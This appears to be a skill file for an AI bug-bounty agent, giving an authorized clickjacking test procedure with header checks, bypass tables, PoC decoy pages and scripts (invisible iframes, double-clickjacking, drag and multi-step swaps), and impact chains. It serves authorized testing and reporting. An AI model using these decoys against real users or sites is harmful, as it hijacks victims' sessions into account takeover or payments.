---
name: clickjacking
aliases: ["tabnabbing", "reverse_tabnabbing"]
category: vulnerabilities
description: Executable clickjacking and UI-redressing procedure - frame-policy capture, bypass ladder, click-target mapping, gesture and double-click tests, delivery and reauth checks, decision tree, false positives, chain to impact, evidence bar, triage-validity impact gate and the platform handoff.
depends_on: [browser-session, triage-validity]
---

# Clickjacking

UI redressing makes the victim's click land on a real control in the target page, by framing that
page invisibly under a decoy or by navigating a window so the second click of a gesture hits it.
"The site is framable" is not the class: framing is a precondition, and the finding is a specific
state-changing action reached by a click the victim did not intend, with the session credential
present and no CSRF token, reauth, OTP or webauthn gesture before it.

The impact gate from `triage-validity` applies before drafting: question 2 (state the harm in one
sentence without "could" or "might") and question 1 (reproducible on demand) are what a framing-only
report fails. A framable page that changes nothing is a hardening note. It produces the policy
capture, the framed proof with a mapped control, delivery condition and state delta.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you see |
|---|---|---|
| Frameable action page | "Another origin cannot render our page" | The action page paints inside the attacker iframe |
| A click is consent | "A click on our control is deliberate" | The click lands on the real control behind a decoy |
| X-Frame-Options as the defense | "XFO closes the class" | ALLOW-FROM is unsupported in Chromium, Safari and Edge; one route without the header is enough |
| CSP frame-ancestors | "CSP is the modern frame control" | Meta-tag CSP cannot enforce it, report-only enforces nothing, a wildcard names a host you can deploy on |
| SameSite as anti-clickjack | "Cross-site cookies protect the action" | Framing is a subresource; Lax rides top-level navigation; None is common for embeds |
| One forced click is the threat model | "One click is what a clickjack needs" | Double-clickjacking uses no frame: opener navigation plus the second click |
| Drag-and-drop is origin-bound | "A drag cannot cross a boundary" | The drag payload is not same-origin gated; it drops into a framed form field |
| Our JS breaks out of frames | "A frame buster protects the page" | Sandbox drops scripts while forms submit; double framing hides top; onbeforeunload cancels the bust |

## Discovery signals

Each row is informational alone; two rows on the same endpoint justify the PoC.

| # | Signal | How to detect |
|---|---|---|
| 1 | No X-Frame-Options | `curl -sI <url> \| grep -i x-frame` is empty |
| 2 | `X-Frame-Options: ALLOW-FROM` | Header contains ALLOW-FROM; unsupported in Chromium, Safari and Edge, so it equals missing |
| 3 | No CSP frame-ancestors | Same curl, grep frame-ancestors; XFO alone is insufficient and may be absent |
| 4 | Wildcard or shared-hosting frame-ancestors | CSP has `*`, `https:`, `*.firebaseapp.com`, `*.herokuapp.com`, `*.netlify.app`, `*.vercel.app`, `*.pages.dev` or `*.github.io` |
| 5 | CSP only via meta tag | Meta http-equiv content-security-policy and no HTTP CSP; browsers ignore frame-ancestors there |
| 6 | Single-click confirm buttons | No reauth, CAPTCHA or typed confirmation before the action |
| 7 | SameSite=None or Lax session cookie | Set-Cookie shows None (rides cross-site requests) or Lax (rides top-level navigation) |
| 8 | State-changing GET or tokenless POST | Action accepts GET, or its POST has no unpredictable CSRF token |
| 9 | Static IDs and stable selectors | `#confirm-delete`, `#grant-access`, `.btn-primary`; alignment stays stable |
| 10 | JS-only frame busting, no header | `if (top !== self)` and no XFO or CSP; a sandbox disables the JS while forms submit |
| 11 | Framable OAuth consent | `/oauth/authorize`, `/oauth/consent`, `/grant` renders in a frame; highest ROI via API scopes |
| 12 | Prefill parameters on framed forms | `?email=`, `?userstoinvite=`, `?recipient=`, `?to=` populate fields, so the attacker controls the value |

## Attack surface

**Framework endpoints:** account deletion, email and phone change, password confirmations; OAuth and
SSO consent (`/authorize`, `/oauth/consent`, `/grant`); 2FA disable or reset, trusted-device add,
recovery-code or backup code reveal; fund movement (send, withdraw, transfer, one-click buy, tip, invoice pay); team
and org actions (invite, role change, transfer ownership); admin toggles (make public, enable or rotate API key, add billing contact); subscription changes (cancel, upgrade, plan, auto-renew).

**Indirect but payable:** tabnabbing and reverse tabnabbing where the opener is framable;
double-clickjacking (Paulos Yibelo, 2024) via window.open plus a follow-up click on the opener;
`allow-forms allow-same-origin` sandbox chaining that strips the frame buster while keeping the
session.

## Defense and bypass matrix

| # | Defense | Bypass | Precondition |
|---|---|---|---|
| 1 | XFO DENY | None; a hard block in every current browser | Move on |
| 2 | XFO SAMEORIGIN | A subdomain takeover gives a same-origin origin | A dangling CNAME under the apex |
| 3 | XFO ALLOW-FROM `<uri>` | Frame from any origin; unsupported by Chromium, Safari and Edge | Victim not on Firefox |
| 4 | CSP `frame-ancestors 'self'` | Takeover or XSS on a `*.target.com` subdomain | An expired S3, Heroku, Azure or GitHub Pages CNAME |
| 5 | CSP `frame-ancestors 'self' *.partner.com` | HTML injection, open redirect or postMessage receiver on a partner host | A nested frame pivot |
| 6 | frame-ancestors in a meta tag | Browsers ignore the directive there | Frame freely |
| 7 | JS buster `if (top !== self) top.location = self.location` | `<iframe sandbox="allow-forms allow-same-origin">` omits allow-scripts | The action is a form post |
| 8 | Buster checks top against self | Double framing: the buster sees middle as top | It does not walk the ancestry |
| 9 | Buster plus navigation | Outer onbeforeunload preventDefault cancels the bust navigation | Chrome shows a dialog; the bust is blocked |
| 10 | CSP `frame-ancestors https:` or `*` | No restriction; frame from any HTTPS origin, or any origin for `*` | None |
| 11 | Wildcard on shared hosting | Deploy on that platform; its host matches the wildcard | An account on it |
| 12 | Typoed directive (`frame-ancestor` singular) | The browser silently ignores the unknown directive | A copy-paste error in the policy |
| 13 | CSP `frame-ancestors 'none'` | None; fully protected | Move on |
| 14 | Reauthentication before the action | A self-XSS or XSS that leaks the reauth token, then the click | A separate XSS primitive |
| 15 | SameSite=Strict session cookie | window.open same-site navigation, or a subdomain takeover | Strict blocks cross-site iframes, not same-site |

## Click targets and severity

| # | Target action | Technique notes | Severity |
|---|---|---|---|
| 1 | OAuth consent (API scopes) | Frame `/oauth/authorize?client_id=<your app>&scope=read:user+write:user&redirect_uri=<yours>`; one click is durable API access, so confirm the redirect_uri allowlist accepts your origin or use a vendored client | High / Critical |
| 2 | Change email (no reauth) | Prefill `?email=` with your address; one click changes it with no confirm-link round trip, then a reset on the new address | High |
| 3 | Disable 2FA or remove recovery | The turn-off or remove-authenticator button removes the strongest factor | High |
| 4 | Move funds, withdraw, pay an invoice | Frame `/transfer/confirm` or `/withdraw/approve`; show money moved between your test accounts | High |
| 5 | Add a trusted device or passkey | Your device becomes trusted; persistent access without credentials | High |
| 6 | Grant admin or transfer ownership | Frame the team page; one click elevates you or transfers the org | Medium / High |
| 7 | Delete account or data | Irreversible; some programs treat it as self-harm | Medium / High |
| 8 | Make a repo, profile or doc public | Visibility toggle; privacy and supply-chain risk | Medium |
| 9 | Install an integration or authorize a webhook | Connect gives your app workspace API access | Medium / High |
| 10 | Follow, like, subscribe | Social only; where the program pays | Low |
| 11 | Any page with no state change | Framing is a header fact; the impact gate fails | Informational, usually N/A |

## Decision tree

```
A sensitive action is in scope and reachable while authenticated.
|
+- Is the frame policy closed (XFO DENY, frame-ancestors 'none')?
|  +- Yes -> test double-clickjacking (Test 5) before stopping.
|  +- No  -> capture the exact policy (Test 1), then frame it (Test 2).
|
+- Does the page render inside the attacker frame?
|  +- No -> a buster, meta-CSP surprise or missed header. Run Test 4.
|  +- Yes -> map the control (Test 2), then settle delivery (Test 3):
|     +- SameSite=Strict and no same-site hop -> stop; another class owns it.
|     +- SameSite=None, Lax on a top-level navigation, or a same-site hop -> continue.
|     +- GET state change or tokenless POST -> one click is enough.
|     +- Token required and unreadable from the frame -> chain a token leak.
|     +- Reauth, OTP or webauthn at action time -> not a clickjack; stop.
|
+- What does one click reach?
|  +- OAuth consent or app install -> durable access (High).
|  +- Email, phone, password, 2FA or recovery -> takeover chain (High).
|  +- Money movement, purchase, plan change -> direct impact (High).
|  +- Org or admin toggle, public switch -> privilege or privacy (Medium to High).
|  +- Nothing state-changing -> framing only, not a finding (triage-validity gate).
|
+- Is interaction the only barrier (an RXSS needs a click, a word must be typed)?
|  +- Yes -> gesture tests are the finding; build the decoy (Tests 6 and 7).
|  +- No  -> single-click PoC and impact proof (Test 8).
|
+- Is an automated victim available (scanner, crawler, preview bot)?
   +- Yes -> deterministic click path, only inside the program's authorization.
   +- No  -> human decoy; the report needs the gesture capture and the state delta.
```

## Test 1: Capture the frame policy of every action route

Frame policy is per route: enumerate sensitive routes plus legacy paths an old client or the Wayback
Machine names (Corpus basis, `given-002`); a protected canonical path does not protect an undocumented
one.

```bash
mkdir -p /tmp/cj && cd /tmp/cj
TARGET="https://target.example"
for route in /account /account/email /account/password /oauth/authorize /settings/2fa /team; do
  echo "== $route"
  curl -sS -D - -o /dev/null "$TARGET$route" \
    | grep -iE '^(x-frame-options|content-security-policy|set-cookie):'
done
```

```python
# frame_policy.py URL: one line per framing and delivery question.
import re, sys, urllib.request
r = urllib.request.urlopen(
    urllib.request.Request(sys.argv[1], headers={"User-Agent": "Mozilla/5.0"}), timeout=15)
head = {k.lower(): v for k, v in r.headers.items()}
body = r.read(400000).decode("utf-8", "replace")
csp = head.get("content-security-policy", "")
anc = re.search(r"frame-ancestors([^;]*)", csp, re.I)
meta = re.search(r'<meta[^>]+http-equiv=["\']?content-security-policy["\']?[^>]*>', body, re.I)
print("xfo:", head.get("x-frame-options") or "MISSING", "| frame-ancestors:",
      anc.group(1).strip() if anc else "MISSING")
print("report-only:", "yes" if "content-security-policy-report-only" in head else "no",
      "| meta-csp:", "yes" if meta else "no")
print("csrf-field:", bool(re.search(r'name=["\'][^"\']*(?:csrf|token|authenticity)', body, re.I)))
# run: python3 frame_policy.py https://target.example/account/email
```

A meta-tag CSP, a report-only policy and `ALLOW-FROM` are not enforcement; if every route carries a
real policy, only bypass rows with a reachable precondition remain.

## Test 2: Frame the action page and map the click target

`browser_session` owns the supervised profile and the evidence; `playwright-cli` or the operator owns
the gesture. Serve the decoy, load it with the victim profile, and measure the control.

```html
<!-- attacker.html: bait above an almost invisible iframe carrying the action page -->
<h2>Claim your reward</h2>
<div style="position:absolute;top:300px;left:300px;padding:18px 32px;background:#16a34a;color:#fff;font:20px sans-serif;z-index:1">Click to claim</div>
<iframe src="https://TARGET/account/email"
        style="position:absolute;top:260px;left:260px;width:900px;height:600px;opacity:0.0001;z-index:2;border:0"
        sandbox="allow-forms allow-same-origin allow-top-navigation-by-user-activation"></iframe>
```

```bash
cd /tmp/cj && python3 -m http.server 8000 --bind 127.0.0.1
# browser_session(action="open")
# browser_session(action="navigate", lease_id="<lease>", url="https://target.example/account/email")
# browser_session(action="screenshot", lease_id="<lease>")
# browser_session(action="checkpoint", lease_id="<lease>")
```

```bash
playwright-cli open "https://target.example/account/email"
playwright-cli find "Save"
playwright-cli eval "el => {const r=el.getBoundingClientRect();return [r.x,r.y,r.width,r.height,el.id]}" e8
playwright-cli screenshot --filename=/tmp/cj/target-button.png
```

```python
# Offset the decoy so its centre lands on the measured button.
btn, frame = (412, 318, 96, 34), (260, 260)
print("bait centre:", frame[0] + btn[0] + btn[2] // 2, frame[1] + btn[1] + btn[3] // 2)
```

The operator opens `http://127.0.0.1:8000/attacker.html` in the victim browser and clicks once. `browser_session` cannot click or submit; when the gate refuses the off-scope decoy origin, run the gesture in the operator profile and import the HAR, then read it with `traffic_search`. If the action URL is the top-level page, you have the Test 5 shape.

## Test 3: Settle delivery: SameSite, CSRF and reauth

A framed page that cannot carry the session cookie to the action is a screenshot, not a clickjack.

```bash
curl -sS -D /tmp/cj/login.h -c /tmp/cj/jar.txt -o /dev/null \
  -X POST "$TARGET/login" \
  --data-urlencode 'username=victim@example.test' \
  --data-urlencode 'password=REPLACE_WITH_TEST_PASSWORD'
grep -i '^set-cookie:' /tmp/cj/login.h | cut -c1-160
```

```python
# Decide delivery from the Set-Cookie attributes captured in login.h.
import re
same, name = "unset", "none"
for line in open("/tmp/cj/login.h", errors="replace"):
    if line.lower().startswith("set-cookie:"):
        m = re.search(r";\s*samesite=([a-z]+)", line, re.I)
        same = m.group(1).lower() if m else "unset"
        name = line.split("=")[0].split(":")[1].strip()
print("cookie:", name, "samesite:", same)
print("iframe:", "yes" if same == "none" else "no, the frame loads logged out")
print("top-level:", "yes" if same != "strict" else "no unless a same-site hop exists")
```

```bash
TOKEN=$(curl -sS -b /tmp/cj/jar.txt "$TARGET/account/email" \
  | python3 -c 'import re,sys
m = re.search(r"name=\"[^\"]*(?:csrf|token|authenticity)[^\"]*\"[^>]*value=\"([^\"]*)\"", sys.stdin.read(), re.I)
print(m.group(1) if m else "")')
echo "token length: ${#TOKEN}"
curl -sS -b /tmp/cj/jar.txt -o /dev/null -w 'baseline %{http_code}\n' \
  -X POST "$TARGET/account/email" -d "email=changed-one@example.test&csrf_token=$TOKEN"
curl -sS -b /tmp/cj/jar.txt -o /dev/null -w 'no-token %{http_code}\n' \
  -X POST "$TARGET/account/email" -d 'email=changed-two@example.test'
curl -sS -b /tmp/cj/jar.txt "$TARGET/account/email" | grep -oE 'changed-(one|two)@example\.test' | head -2
```

`SameSite=None` is direct iframe delivery; `Lax` rides top-level navigation only, so an iframe action needs a top-level navigation or a same-site hop; `Strict` needs the hop. A validated token unreadable from the frame blocks framing alone, and a password, OTP or webauthn demand stops the click.

## Test 4: Run the bypass ladder

Sandbox first, then nesting, then the navigation cancel, then the policy rows from Test 1.

```bash
TARGET="https://target.example"
cat > /tmp/cj/frame-sandbox.html <<HTML
<iframe src="$TARGET/account/email" sandbox="allow-forms allow-same-origin" style="position:fixed;inset:0;width:100%;height:100%;border:0"></iframe>
HTML
cat > /tmp/cj/middle.html <<HTML
<iframe src="$TARGET/account/email" style="position:fixed;inset:0;width:100%;height:100%;border:0"></iframe>
HTML
cat > /tmp/cj/frame-double.html <<HTML
<iframe src="/middle.html" style="position:fixed;inset:0;width:100%;height:100%;border:0"></iframe>
HTML
```

```bash
playwright-cli open "file:///tmp/cj/frame-sandbox.html"
playwright-cli eval "() => {const f=document.querySelector('iframe');return [f && f.src, f && f.getAttribute('sandbox')]}"
playwright-cli eval "() => location.href"          # unchanged: the buster is dead
playwright-cli screenshot --filename=/tmp/cj/byp-sandbox.png
playwright-cli open "file:///tmp/cj/frame-double.html"
playwright-cli screenshot --filename=/tmp/cj/byp-double.png
```

A buster that navigates is cancelled by an outer `onbeforeunload` calling `event.preventDefault()`;
Chrome shows a dialog. The policy rows come from the capture: meta-only CSP, `ALLOW-FROM` outside
Firefox and a typo are no protection, `https:` or `*` is no restriction.

## Test 5: Double-clickjacking when framing is closed

No iframe is involved, so XFO, frame-ancestors and SameSite are irrelevant. The first press fires
mousedown in the prompt window; that handler navigates the opener to the action and closes the prompt;
the second press lands on the exposed control.

```html
<!-- attacker.html -->
<button onclick="window.open('/step.html', 'cj', 'width=520,height=640')">Start the check</button>
```

```html
<!-- step.html: the prompt window -->
<style>body{margin:0;font:24px sans-serif;display:grid;place-items:center;height:100vh}</style>
<p>Double-click anywhere to continue</p>
<script>
var opener = window.opener;
window.addEventListener('mousedown', function () {
  opener.location = 'https://target.example/oauth/authorize?client_id=APP_ID&scope=read+write';
  window.close();
}, { once: true });
</script>
```

```bash
python3 -m http.server 8000 --bind 127.0.0.1 --directory /tmp/cj
playwright-cli open "file:///tmp/cj/attacker.html"
playwright-cli click e1
playwright-cli tab-select 1
playwright-cli mousemove 260 300
playwright-cli mousedown
playwright-cli mouseup
playwright-cli tab-select 0
playwright-cli eval "() => location.href"
```

The proof needs the opener URL to be the action URL and the click coordinate at the button's measured
centre. A popup blocker that refuses a window without a gesture is why the first click exists; name
per-browser policy. If the click misses, align and repeat.

## Test 6: Gesture theft: drag, keyboard, cursor, touch

These matter when the action needs a dragged value, a typed confirmation, or a cursor the victim watches; the focus variant uses autofocus or programmatic focus on the invisible frame input.

```bash
cat > /tmp/cj/drag.html <<HTML
<h2>Drag the prize into the box</h2>
<div draggable="true" style="padding:20px;background:#f59e0b">new-email@example.test</div>
<iframe src="https://target.example/account/email" sandbox="allow-forms allow-same-origin" style="position:fixed;right:8px;bottom:8px;width:640px;height:480px;opacity:0.0001"></iframe>
HTML
cat > /tmp/cj/focus.html <<HTML
<h2>Type the word to continue</h2>
<iframe src="https://target.example/settings/delete" sandbox="allow-forms allow-same-origin" style="position:fixed;inset:0;width:100%;height:100%;border:0;opacity:0.0001"></iframe>
HTML
```

```bash
playwright-cli open "file:///tmp/cj/drag.html"
playwright-cli mousemove 180 120
playwright-cli mousedown
playwright-cli mousemove 900 640
playwright-cli mouseup
playwright-cli screenshot --filename=/tmp/cj/drag.png
playwright-cli open "file:///tmp/cj/focus.html"
playwright-cli type "DELETE"
playwright-cli press Enter
playwright-cli screenshot --filename=/tmp/cj/typed.png
```

Cursor jacking is CSS: hide the cursor, draw a fake one offset from the click point, and set decoys to `pointer-events: none`. Touch hijacking is the mobile twin: WebViews and in-app browsers often strip XFO for embeds, touchstart and touchend replay across the frame boundary, and one full-screen tap covers the action area.

## Test 7: Multi-step state swap

When the action is a sequence, the decoy is a game and the iframe swaps behind the same coordinate.

```bash
cat > /tmp/cj/steps.html <<'HTML'
<html><body>
<iframe id="stage" src="https://target.example/settings" style="position:fixed;inset:0;width:100%;height:100%;border:0"></iframe>
<div style="position:fixed;left:40%;top:40%;width:120px;height:40px;background:#2563eb;color:#fff;z-index:2;pointer-events:none">Click</div>
<script>
const stage = document.getElementById('stage');
const steps = ['/settings', '/settings/delete-confirm', '/settings/delete'];
let i = 0;
setInterval(function(){i=(i+1)%steps.length;stage.src='https://target.example'+steps[i]}, 2000);
</script>
</body></html>
HTML
playwright-cli open "file:///tmp/cj/steps.html"
playwright-cli screenshot --filename=/tmp/cj/steps-a.png
sleep 2 && playwright-cli screenshot --filename=/tmp/cj/steps-b.png
sleep 2 && playwright-cli screenshot --filename=/tmp/cj/steps-c.png
```

The proof is the phase screenshots plus the final state and a 15-second operator video. A decoy game (whack-a-mole, fake captcha) whose clicks line up with the real control is the believable version; text-only claims are closed as unclear. A click landing on the wrong control is a timing problem, and the screenshot must show it.

## Test 8: Prove impact on a controlled account

The finding is the state delta read back with the victim session; two controlled principals turn "my
account changed" into a principal marker.

```bash
# obsidra_test_account(action="plan", host="target.example")
# obsidra_test_account(action="register", host="target.example", max_accounts=2)
# obsidra_test_account(action="reveal", id="<victim id>", reveal=true)
# obsidra_test_account(action="email_check", email="<attacker mailbox>",
#   subject_contains="verify", link_regex="https?://target\\.example/[^\\s]+")
```

```bash
curl -sS -b /tmp/cj/jar.txt "$TARGET/account" -o /tmp/cj/before.html
# Operator runs the decoy with the victim profile; the click is the only interaction.
curl -sS -b /tmp/cj/jar.txt "$TARGET/account" -o /tmp/cj/after.html
```

```python
# Compare the principal markers the action should have changed.
import re
for name in ("before", "after"):
    html = open("/tmp/cj/" + name + ".html", encoding="utf-8", errors="replace").read()
    email = re.search(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+", html)
    mfa = re.search(r"(disabled|enabled)", html, re.I)
    print(name, "email:", email.group(0) if email else "none", "2fa:", mfa.group(1) if mfa else "none")
```

For an email-change chain, request the reset on the new address and show the mail arriving with `obsidra_test_account(action="email_check", ...)`. For a money action, show both controlled accounts and the transaction row. Revert when possible; the report states whose principal changed and which session did it.

## Advanced technique notes

- **Redirect-chain same-origin framing.** A path traversal or open redirect on a trusted subdomain can
  land the iframe on the target's origin. The Google Docs chain used a YouTube embed ID path traversal to
  `/signin?next=`, an open redirect and `accounts.youtube.com/SetSID` to frame `docs.google.com`
  same-origin, hijacking the Drive share dialog in one click with a layered overlay.
- **postMessage bridge.** Navigating a child iframe to `about:blank` keeps a message listener alive while
  the sandbox still posts to it; the Office Editing chain used this to leak Drive documents. A handler
  trusting a substring or null origin is the same bridge with a weaker check; `postmessage-security` owns
  the handler bug, this skill owns the click that loads it.
- **Disabled controls are client-side.** A disabled button is disabled in the DOM, not in the handler:
  enumerate the endpoint behind it and submit the form inside the frame. The SVG-filter iframe
  enumeration in the Office editing chain followed the same rule.
- **Automated victims.** A scanner, crawler or link-preview bot that auto-clicks is a deterministic
  victim (inverted clickjacking): if the target processes attacker-controlled HTML and a tool follows it,
  automation replaces the human click. Test only automation the program authorizes.
- **Dialog origin attribution.** Verify that permission and confirmation dialogs triggered by web content
  attribute to the correct origin; misattribution enables consent or permission phishing without framing,
  the same trust failure on a different surface.

## Validation

1. The sensitive page renders inside the attacker frame, with the attacker URL visible and the framed
   content recognizable.
2. The state change is read back from the server with the victim session: email changed, session
   terminated, app authorized, transaction recorded.
3. The victim did not intentionally click the real control: narrate the decoy and show the hit area
   against the measured control.
4. Reproduced in current stable Chrome or Firefox with versions named; never a dead browser.
5. The delivery condition is confirmed: SameSite value, CSRF guard, reauth. A clickjack that cannot
   carry the session to the action is theoretical.
6. Before and after are time-stamped with two controlled accounts, browser and OS stated; the change is
   reverted when possible and the revert recorded.

## False positives

- A framable page with no state-changing action (static marketing, docs copy, login without autologin)
  is informational.
- An action that needs password re-entry, OTP or a webauthn gesture cannot be produced by a click.
- `SameSite=Strict` with no same-site hop, or `SameSite=Lax` with only an iframe, is not deliverable:
  the frame loads logged out.
- `X-Frame-Options: SAMEORIGIN` with no reachable subdomain, open redirect or XSS is protected; the
  header is not a bug.
- A page framable only from localhost or an allowlisted origin you happen to control has no delivery
  path; record the precondition you would need.
- A validated token that is unreadable from a framed page leaves framing short of the action.
- "The user would notice" is a decoy-design objection: answer it with a believable decoy and a video,
  or accept the lower severity.
- "It requires social engineering" describes every clickjack; cite the program policy instead.
- A program that excludes clickjacking may still accept a demonstrated takeover chain under
  authentication; write the chain against the action.
- A state change on your own account is a proof of the primitive, not proof of victim impact; state
  whose account the delta belongs to.

## Chain to impact

| # | Chain | Severity | How it works |
|---|---|---|---|
| 1 | Clickjack to OAuth consent to account takeover | Critical | Frame the authorize page with your registered client and scopes; one decoy click grants durable API access, so read mail, change the password through the API, exfiltrate data. The Slack integration clickjack and the Google Docs chain used this shape. |
| 2 | Clickjack to email change to reset to takeover | High / Critical | Prefill the new address, one click changes it, then reset on the attacker address. |
| 3 | Clickjack to integration install to exfiltration | High | Frame Connect; the victim account links to your service, so notifications, webhooks or API data route to you. |
| 4 | Clickjack to CSRF token leak to further CSRF | Medium / High | A same-origin framed page reads the token through a postMessage listener, then submits a second form carrying it. |
| 5 | Subdomain takeover to frame-ancestors bypass to clickjack | High | Prove the dangling CNAME, claim the origin, frame from the taken-over subdomain to satisfy `frame-ancestors 'self'`. |
| 6 | Clickjack to drag-and-drop to stored XSS | High | Drag an HTML payload into a rich-text comment field; the sanitizer trusts drop-origin content and the payload fires for every viewer. |
| 7 | Clickjack plus interaction-gated reflected XSS | Medium / High | RXSS that needs a click (`url=javascript:` in an href) is self-only without clickjacking; frame the page with the payload and one decoy click executes it, the shape used in multiple DoD program reports. |
| 8 | Clickjack to scanner or crawler RCE | Critical | Serve the page to a scanner (Burp, Nessus); its auto-click logic triggers the overlay and navigates the headless browser to `file://` or a custom protocol handler, the shape PortSwigger reported. |

A chain row needs a demonstrated postcondition; framing without impact is not a finding and fails the
`triage-validity` impact questions.

## Evidence bar

- The endpoint, raw XFO and CSP headers (report-only and meta too), the cookie and SameSite values,
  the CSRF guard and reauth state.
- The attacker page HTML and the exact offset placing the decoy over the measured control.
- The state delta read from the server with the victim session, before and after, time-stamped, plus the
  second principal when the action is cross-account.
- The gesture capture: operator HAR imported through `browser_session`, screenshots, and a 15-second
  video or phase screenshots for a multi-step chain.
- The browser and OS versions, the frame-busting JS found, and the exact bypass used (sandbox, double
  frame, opener trick, policy row).
- For OAuth, the app authorized and the scope proven from another session; for money, both controlled
  accounts named.
- Rejected: a frame-loading screenshot alone, a header matrix alone, a same-account change as victim
  impact, "the user would notice" without a decoy demo, and a tool report with no state change.

## Platform execution path

1. `chain-building` with `vulnclass="clickjacking"` before the first request; fall back to
   `family="vulnerabilities"` or `text` when the name does not resolve.
2. `program_intel` with `action="scope"` to confirm the host and class in scope; `action="detail"` when
   the policy bounds account testing or excludes UI redressing.
3. `traffic_search` with `host` and `contains` for the action route, Set-Cookie pair and captured POST;
   limit 10 and page with `page`; `traffic_get` by row `id`; `traffic_blob` by hash when truncated.
4. `obsidra_test_account` with `action="plan"` and `host`; `action="register"` with `max_accounts=2`;
   `action="list"`; `action="reveal"` with `reveal=true` only when a login needs it;
   `action="email_check"` with `subject_contains` and `link_regex`; `action="delete"` at the end.
5. `browser_session` with `action="open"` for the lease, `action="navigate"` to the action page,
   `action="screenshot"` for evidence, `action="checkpoint"` around a login and `action="har"` for the
   operator gesture capture. It cannot click or submit: its only field action is approval-gated
   `navigate` with a `fill` map, which sets values and presses nothing; gestures run via the operator or
   `playwright-cli`.
6. Navigation refuses an off-scope attacker origin by design: serve the decoy from the lab origin, run the
   gesture in the operator profile or `playwright-cli`, and import the HAR, since the browser asset gate
   will not load the decoy page as evidence.
7. `insert_assets` with one `endpoint` asset per action: `url`, `method`, and `params` as
   `{location: "body"|"query"|"header", name, value, type}`.
8. `record_fact` once per verdict: `summary` the conclusion, `detail` the action, frame policy and
   delivery, `evidence` status, size and before/after marker, `confidence` `observed` or `inferred`.
9. `report_finding` with `vulnclass="clickjacking"`, a `name` of class plus action within 96 characters,
   `severity`, `summary`, `evidence` (policy, decoy, click, state delta), `description`, `impact`,
   `remediation`, `asset_ids`, `intent_id` and `traffic_refs` (`baseline`, `proof`, `verification`,
   `supporting`).
10. `bind_finding_traffic` with the `finding_id` and verified `traffic_refs`, then `get_finding_traffic`
    and `update_finding_report` with the `evidence_version` read; `list_findings` or `list_task_findings`
    first for duplicates; `honeypot_check` before a long loop; `update_finding_escalation` and
    `confirm_finding_escalation` for the chain.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-007` | DoubleClickjacking: the first press fires mousedown, the prompt closes, `window.opener` is navigated to the action, and the second click lands on it; XFO, frame-ancestors and SameSite are irrelevant with no frame. Test 5 and the one-forced-click row come from this record; its failure modes are coordinate alignment (its helper measures the button), popup policy (the first gesture opens the window) and a target with no gesture check. |
| `synack-001` | OAuth consent is a state-changing decision worth a click: when XFO closed framing on the flow, consent CSRF was the remaining path to the same decision, and a token-looking parameter was not validated. Click target row 1 and chain row 1 inherit that framing; the impact gate is why the report is written against the action, not the header. |
| `synack-048` | postMessage origin checks fail three ways: no check, a substring check defeated by a domain you register, and `origin === window.origin` where both sides read null in a sandboxed iframe. The postMessage bridge note and the token-leak chain row rest on that origin-trust gap. |
| `synack-070` | A wildcard `targetOrigin` plus no opener check leaked the auth token to any opener on load. The read is handed out without a click, which is why the gesture chain is needed only for the action. |
| `synack-063` | A dangling CNAME takeover gives script on a subdomain, and a subdomain is the same origin for `frame-ancestors 'self'`, so bypass rows 2 and 4 have a real precondition; a takeover with no impact is access, not proof. |
| `given-002` | A retired client build is a route oracle for endpoints the current UI no longer calls; frame policy is per route, so Test 1 enumerates those legacy paths too. |

## Summary

Clickjacking pays when a specific, session-backed, irreversible action fires through a decoy the victim
realistically clicks, and the state change is read back. Framing alone is a header fact. The procedure
is: capture the policy on every route, map the control, settle cookie and guard delivery, run the bypass
ladder or the double-click path, prove the delta on two controlled accounts, then hand the evidence to
the platform with the impact gate cited. Everything else is a hardening note.
